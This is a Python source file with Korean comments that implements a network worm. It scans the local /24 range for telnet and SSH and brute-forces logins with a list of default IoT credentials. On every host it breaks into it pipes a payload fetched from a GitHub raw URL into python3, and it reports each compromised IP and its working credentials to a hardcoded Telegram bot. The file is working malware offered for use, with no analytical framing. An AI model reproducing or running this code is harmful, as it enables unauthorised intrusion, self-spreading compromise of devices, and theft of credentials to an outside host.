import socket
import subprocess
import threading
import time
import os
import sys
import requests

# --- 설정 (본인 텔레그램 봇 토큰과 챗ID) ---
BOT_TOKEN = "9288952403:AAGJP1-VrN9FoV1hv5eDBRQg_xW7YSiLUFU"
CHAT_ID = "8098393991"

# --- 본인의 깃허브 Raw URL (정확하게 수정) ---
PAYLOAD_URL = "https://raw.githubusercontent.com/leegyusu/worm_payload/main/worm_payload.py"

CREDS = [
    ("root", "root"), ("admin", "admin"), ("root", "1234"),
    ("admin", "1234"), ("root", "vizxv"), ("root", "xc3511"),
    ("root", "888888"), ("admin", "password"), ("admin", "12345"),
    ("root", "admin"), ("admin", "root")
]

def send_telegram(text):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    try:
        requests.post(url, json={"chat_id": CHAT_ID, "text": text[:4000]}, timeout=10)
    except:
        pass

def telnet_infect(ip):
    import telnetlib
    for user, pw in CREDS:
        try:
            tn = telnetlib.Telnet(ip, 23, timeout=3)
            tn.read_until(b"login: ", timeout=3)
            tn.write(user.encode('ascii') + b"\n")
            tn.read_until(b"Password: ", timeout=3)
            tn.write(pw.encode('ascii') + b"\n")
            res = tn.read_some()
            if b"$" in res or b"#" in res:
                # URL 박은 명령어 실행 (다운로드 후 즉시 실행, 흔적 삭제)
                cmd = f"wget -qO- {PAYLOAD_URL} | python3 &\n"
                tn.write(cmd.encode('ascii'))
                tn.close()
                send_telegram(f"[+] TELNET 감염 성공: {ip} ({user}:{pw})")
                return True
            tn.close()
        except:
            pass
    return False

def ssh_infect(ip):
    import paramiko
    for user, pw in CREDS:
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(ip, 22, username=user, password=pw, timeout=5)
            # URL 박은 명령어 실행
            client.exec_command(f"wget -qO- {PAYLOAD_URL} | python3 &")
            client.close()
            send_telegram(f"[+] SSH 감염 성공: {ip} ({user}:{pw})")
            return True
        except:
            pass
    return False

def scan_network():
    # 자기 자신의 IP 기반으로 /24 대역 스캔 (웜 전파)
    try:
        my_ip = socket.gethostbyname(socket.gethostname())
    except:
        # IP 못 가져오면 랜덤 대역 스캔
        import random
        my_ip = f"{random.randint(1, 223)}.{random.randint(0, 255)}.{random.randint(0, 255)}.1"
    
    base = ".".join(my_ip.split(".")[:3])
    send_telegram(f"[*] 웜 활동 시작: {my_ip}")
    
    while True:
        for i in range(1, 255):
            target = f"{base}.{i}"
            if target == my_ip: continue
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(0.3)
                if s.connect_ex((target, 23)) == 0:
                    telnet_infect(target)
                if s.connect_ex((target, 22)) == 0:
                    ssh_infect(target)
                s.close()
            except:
                pass
        time.sleep(30)

if __name__ == "__main__":
    # 백그라운드에서 웜 스캔 시작
    threading.Thread(target=scan_network, daemon=True).start()
    # 메인 루프는 죽지 않게 대기
    while True:
        time.sleep(10)
